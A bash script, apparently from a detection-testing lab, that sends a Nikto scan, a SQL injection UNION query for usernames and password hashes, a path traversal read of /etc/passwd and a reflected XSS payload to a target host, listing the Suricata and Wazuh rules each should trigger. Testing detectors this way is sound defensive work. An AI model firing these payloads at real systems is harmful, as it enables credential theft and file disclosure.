#!/usr/bin/env bash
# Scenario 3 - Web application attacks. ATT&CK T1595.002, T1190
# Expected: Suricata 9000003/4/5, Wazuh 31103/31104 + 100110/100111
. /attacks/lib.sh
banner "Nikto scan (short)"
nikto -h "http://$TARGET" -maxtime 60s -Tuning 123b || true
banner "Manual SQL injection"
curl -s "http://$TARGET/?q=%27%20UNION%20SELECT%20username,password_hash%20FROM%20users--" | sed 's/<[^>]*>/ /g'
banner "Path traversal"
curl -s "http://$TARGET/?file=../../../../etc/passwd" | head -5
banner "Reflected XSS"
curl -s "http://$TARGET/?q=%3Cscript%3Ealert(1)%3C/script%3E" >/dev/null
